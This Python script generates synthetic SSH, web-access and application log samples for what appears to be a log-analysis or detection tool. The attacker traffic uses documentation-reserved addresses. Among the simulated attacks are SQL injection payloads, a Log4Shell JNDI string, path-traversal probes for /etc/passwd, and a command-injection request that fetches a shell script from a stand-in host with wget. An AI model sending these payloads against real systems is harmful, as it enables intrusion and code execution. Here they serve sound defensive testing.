#!/usr/bin/env python3
"""Generate the synthetic sample logs in ``samples/``.

Everything here is made up. Attacker addresses come from the ranges reserved
for documentation (RFC 5737: 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24)
and "normal" users come from private 10.0.0.0/8 space, so the samples never
point at a real host. The output is deterministic (fixed seed).

    python scripts/generate_samples.py [output-dir]
"""

from __future__ import annotations

import json
import random
import sys
from datetime import UTC, datetime, timedelta
from pathlib import Path

rng = random.Random(1337)
START = datetime(2026, 12, 21, 8, 0, 0, tzinfo=UTC)

BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
]
PAGES = ["/", "/about", "/pricing", "/blog", "/blog/hello-world", "/contact", "/static/app.css", "/static/app.js",
         "/api/products", "/api/cart", "/login", "/favicon.ico"]  # fmt: skip
WORDLIST = ["admin", "backup", "old", "test", "dev", "staging", "config", "uploads", "private", "db", "sql", "api/v1",
            "api/v2", "cgi-bin", "server-status", "phpmyadmin", "wp-admin", "wp-content", "vendor", ".git/HEAD",
            "console", "debug", "logs", "tmp", "cache", "install", "setup", "shell", "secret", "internal"]  # fmt: skip
USERS = ["root", "admin", "test", "oracle", "postgres", "ubuntu", "guest", "user", "ftp", "pi", "git", "jenkins",
         "deploy", "support", "mysql", "hadoop", "ansible", "minecraft", "www-data", "steam"]  # fmt: skip


def syslog_ts(ts: datetime) -> str:
    return f"{ts:%b} {ts.day:>2} {ts:%H:%M:%S}"


def clf_ts(ts: datetime) -> str:
    return ts.strftime("%d/%b/%Y:%H:%M:%S +0000")


def normal_ip() -> str:
    return f"10.{rng.randint(0, 3)}.{rng.randint(0, 255)}.{rng.randint(2, 254)}"


# --- auth.log ------------------------------------------------------------------


def auth_log() -> list[str]:
    entries: list[tuple[datetime, str]] = []
    pid = 4000

    def sshd(ts: datetime, msg: str) -> None:
        nonlocal pid
        pid += rng.randint(1, 7)
        entries.append((ts, f"{syslog_ts(ts)} bastion sshd[{pid}]: {msg}"))

    # Background: legitimate key-based logins, cron and sudo noise.
    for _ in range(90):
        ts = START + timedelta(seconds=rng.randint(0, 12 * 3600))
        ip, user = normal_ip(), rng.choice(["alice", "deploy", "backup", "monitor"])
        port = rng.randint(40000, 65000)
        sshd(ts, f"Accepted publickey for {user} from {ip} port {port} ssh2: ED25519 SHA256:redacted")
        sshd(ts + timedelta(minutes=rng.randint(1, 50)), f"Disconnected from user {user} {ip} port {port}")
    for i in range(40):
        ts = START + timedelta(minutes=18 * i)
        entries.append((ts, f"{syslog_ts(ts)} bastion CRON[{9000 + i}]: pam_unix(cron:session): session opened"))
    for _ in range(12):
        ts = START + timedelta(seconds=rng.randint(0, 12 * 3600))
        entries.append((ts, f"{syslog_ts(ts)} bastion sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; COMMAND=/bin/ls"))

    # A typo here and there from a real user: below every threshold.
    for _ in range(3):
        ts = START + timedelta(seconds=rng.randint(0, 12 * 3600))
        sshd(ts, f"Failed password for alice from 10.0.4.20 port {rng.randint(40000, 65000)} ssh2")

    # 1) Fast password brute force that eventually succeeds -> critical.
    ts = START + timedelta(hours=3, minutes=12)
    for _ in range(64):
        ts += timedelta(seconds=rng.uniform(1.5, 4.5))
        user = rng.choice(["root", "admin", "admin", "ubuntu"])
        if user == "ubuntu":
            sshd(ts, f"Failed password for invalid user ubuntu from 203.0.113.45 port {rng.randint(30000, 60000)} ssh2")
        else:
            sshd(ts, f"Failed password for {user} from 203.0.113.45 port {rng.randint(30000, 60000)} ssh2")
    ts += timedelta(seconds=3)
    sshd(ts, "Accepted password for admin from 203.0.113.45 port 51122 ssh2")

    # 2) Username enumeration / spraying, no success.
    ts = START + timedelta(hours=6, minutes=40)
    for _ in range(45):
        ts += timedelta(seconds=rng.uniform(5, 15))
        user = rng.choice(USERS[2:])
        port = rng.randint(30000, 60000)
        sshd(ts, f"Invalid user {user} from 198.51.100.23 port {port}")
        sshd(ts + timedelta(seconds=1), f"Failed password for invalid user {user} from 198.51.100.23 port {port} ssh2")

    # 3) A patient guesser who stays under the threshold (shows why windows matter).
    for hour in (1, 4, 7, 10):
        ts = START + timedelta(hours=hour, minutes=rng.randint(0, 59))
        sshd(ts, f"Failed password for root from 192.0.2.77 port {rng.randint(30000, 60000)} ssh2")

    # 4) Scanner that connects and never speaks SSH.
    ts = START + timedelta(hours=2)
    for _ in range(6):
        ts += timedelta(seconds=rng.randint(20, 90))
        sshd(ts, f"Did not receive identification string from 198.51.100.200 port {rng.randint(30000, 60000)}")

    return [line for _, line in sorted(entries, key=lambda item: item[0])]


# --- access.log ----------------------------------------------------------------


def access_line(ts: datetime, ip: str, method: str, path: str, status: int, ua: str, size: int | None = None) -> str:  # noqa: PLR0917
    size = size if size is not None else (rng.randint(200, 40000) if status == 200 else rng.randint(0, 600))
    return f'{ip} - - [{clf_ts(ts)}] "{method} {path} HTTP/1.1" {status} {size} "-" "{ua}"'


def access_log() -> list[str]:
    entries: list[tuple[datetime, str]] = []

    def add(ts: datetime, *args: object) -> None:
        entries.append((ts, access_line(ts, *args)))  # type: ignore[arg-type]

    # Background traffic.
    for _ in range(2500):
        ts = START + timedelta(seconds=rng.randint(0, 12 * 3600))
        path = rng.choice(PAGES)
        status = rng.choices([200, 304, 404, 302], weights=[80, 12, 3, 5])[0]
        add(ts, normal_ip(), "GET", path, status, rng.choice(BROWSERS))
    # Internal health checks with a scripted client (allowlisted in examples/rules.toml).
    for minute in range(0, 12 * 60, 5):
        add(START + timedelta(minutes=minute), "10.0.0.5", "GET", "/healthz", 200, "python-requests/2.32.3", 17)

    # 1) Directory brute force with gobuster.
    ts = START + timedelta(hours=1, minutes=30)
    for word in WORDLIST * 4:
        ts += timedelta(milliseconds=rng.randint(80, 300))
        suffix = rng.choice(["", ".php", ".bak", ".zip"])
        add(ts, "203.0.113.10", "GET", f"/{word}{suffix}", 404, "gobuster/3.6")

    # 2) sqlmap against a product endpoint.
    ts = START + timedelta(hours=2, minutes=5)
    payloads = ["1%27%20OR%20%271%27%3D%271", "1%20UNION%20ALL%20SELECT%20NULL%2CNULL--", "1%20AND%20SLEEP(5)",
                "1%27%29%20AND%20BENCHMARK(5000000%2CMD5(1))--"]  # fmt: skip
    for i in range(24):
        ts += timedelta(seconds=rng.randint(1, 4))
        status = 200 if i % 6 else 500
        add(ts, "203.0.113.66", "GET", f"/api/products?id={rng.choice(payloads)}", status,
            "sqlmap/1.8.11#stable (https://sqlmap.org)")  # fmt: skip

    # 3) A noisy opportunistic scanner: Log4Shell, traversal and secret probes.
    ts = START + timedelta(hours=4, minutes=44)
    jndi = "${jndi:ldap://192.0.2.150:1389/a}"
    for path, ua in [
        ("/", jndi),
        ("/?x=%24%7Bjndi%3Aldap%3A%2F%2F192.0.2.150%2Fa%7D", BROWSERS[0]),
        ("/.env", BROWSERS[0]),
        ("/.git/config", BROWSERS[0]),
        ("/static/..%2f..%2f..%2fetc/passwd", BROWSERS[0]),
        ("/download?file=../../../../etc/passwd", BROWSERS[0]),
        ("/cgi-bin/luci/;stok=/locale?form=country&cmd=;wget%20http://192.0.2.150/x.sh", "Mozilla/5.0"),
        ("/phpmyadmin/index.php", BROWSERS[0]),
    ]:
        ts += timedelta(seconds=rng.randint(2, 6))
        add(ts, "192.0.2.150", "GET", path, 404, ua)

    # 4) WordPress login brute force over HTTP.
    ts = START + timedelta(hours=8, minutes=2)
    for _ in range(40):
        ts += timedelta(seconds=rng.uniform(1, 3))
        add(ts, "198.51.100.99", "POST", "/wp-login.php", 401, "Mozilla/5.0 (compatible; WPBot/1.0)")

    # 5) Requests with no user agent at all.
    for _ in range(5):
        ts = START + timedelta(hours=9, seconds=rng.randint(0, 600))
        add(ts, "198.51.100.31", "GET", "/", 200, "-")

    # 6) Outage: the checkout API falls over for a few minutes.
    outage = START + timedelta(hours=10, minutes=15)
    for _ in range(140):
        ts = outage + timedelta(seconds=rng.randint(0, 239))
        add(ts, normal_ip(), "POST", "/api/checkout", rng.choice([500, 502, 503, 503]), rng.choice(BROWSERS))
    for _ in range(20):  # a trickle of ordinary errors elsewhere in the day
        ts = START + timedelta(seconds=rng.randint(0, 12 * 3600))
        add(ts, normal_ip(), "GET", "/api/cart", 500, rng.choice(BROWSERS))

    # 7) A TLS handshake sent to the plain-HTTP port (malformed request line).
    ts = START + timedelta(hours=5)
    entries.append((ts, f'198.51.100.200 - - [{clf_ts(ts)}] "\\x16\\x03\\x01\\x02\\x00\\x01" 400 157 "-" "-"'))

    return [line for _, line in sorted(entries, key=lambda item: item[0])]


# --- app.jsonl -----------------------------------------------------------------


def iso(ts: datetime) -> str:
    return ts.isoformat(timespec="milliseconds").replace("+00:00", "Z")


def app_jsonl() -> list[str]:
    entries: list[tuple[datetime, dict[str, object]]] = []

    for _ in range(600):
        ts = START + timedelta(seconds=rng.randint(0, 12 * 3600))
        entries.append((ts, {"timestamp": iso(ts), "level": "info", "service": "shop-api",
                             "event": "request", "client_ip": normal_ip(), "path": rng.choice(PAGES),
                             "status": 200, "latency_ms": rng.randint(4, 180)}))  # fmt: skip
    for _ in range(40):
        ts = START + timedelta(seconds=rng.randint(0, 12 * 3600))
        user = rng.choice(["alice", "bob", "carol", "dave"])
        entries.append((ts, {"timestamp": iso(ts), "level": "info", "service": "auth",
                             "event": "login_success", "user": user, "client_ip": normal_ip()}))  # fmt: skip

    # Firewall: a SYN scan across many ports (epoch-millisecond timestamps, ECS-style keys).
    ts = START + timedelta(hours=5, minutes=30)
    for port in rng.sample(range(1, 10000), 120):
        ts += timedelta(milliseconds=rng.randint(20, 200))
        entries.append((ts, {"ts": int(ts.timestamp() * 1000), "event": {"action": "connection_blocked"},
                             "source": {"ip": "203.0.113.200"}, "destination": {"port": port},
                             "log": {"level": "notice"}}))  # fmt: skip
    # A normal client hitting the usual ports is not a scan.
    for _ in range(30):
        ts = START + timedelta(seconds=rng.randint(0, 12 * 3600))
        entries.append((ts, {"ts": int(ts.timestamp() * 1000), "event": {"action": "connection_allowed"},
                             "source": {"ip": "10.1.2.3"}, "destination": {"port": rng.choice([80, 443])},
                             "log": {"level": "info"}}))  # fmt: skip

    # Credential stuffing against the app, ending in a takeover.
    ts = START + timedelta(hours=7, minutes=10)
    for _ in range(18):
        ts += timedelta(seconds=rng.uniform(2, 8))
        entries.append((ts, {"timestamp": iso(ts), "level": "warning", "service": "auth", "event": "login_failed",
                             "user": rng.choice(["carol", "carol", "bob", "erin"]),
                             "client_ip": "198.51.100.77", "reason": "bad_password"}))  # fmt: skip
    ts += timedelta(seconds=4)
    entries.append((ts, {"timestamp": iso(ts), "level": "info", "service": "auth", "event": "login_success",
                         "user": "carol", "client_ip": "198.51.100.77"}))  # fmt: skip

    # Database trouble: a burst of error-level records.
    burst = START + timedelta(hours=10, minutes=16)
    for _ in range(60):
        ts = burst + timedelta(seconds=rng.randint(0, 150))
        entries.append((ts, {"timestamp": iso(ts), "level": "error", "service": "shop-api",
                             "message": "database timeout after 5000ms", "path": "/api/checkout",
                             "status": 503, "client_ip": normal_ip()}))  # fmt: skip

    entries.sort(key=lambda item: item[0])
    return [json.dumps(record, separators=(",", ":")) for _, record in entries]


def main() -> None:
    out = Path(sys.argv[1] if len(sys.argv) > 1 else Path(__file__).resolve().parent.parent / "samples")
    out.mkdir(parents=True, exist_ok=True)
    for name, lines in (("auth.log", auth_log()), ("access.log", access_log()), ("app.jsonl", app_jsonl())):
        (out / name).write_text("\n".join(lines) + "\n", encoding="utf-8")
        print(f"wrote {out / name} ({len(lines)} lines)")


if __name__ == "__main__":
    main()
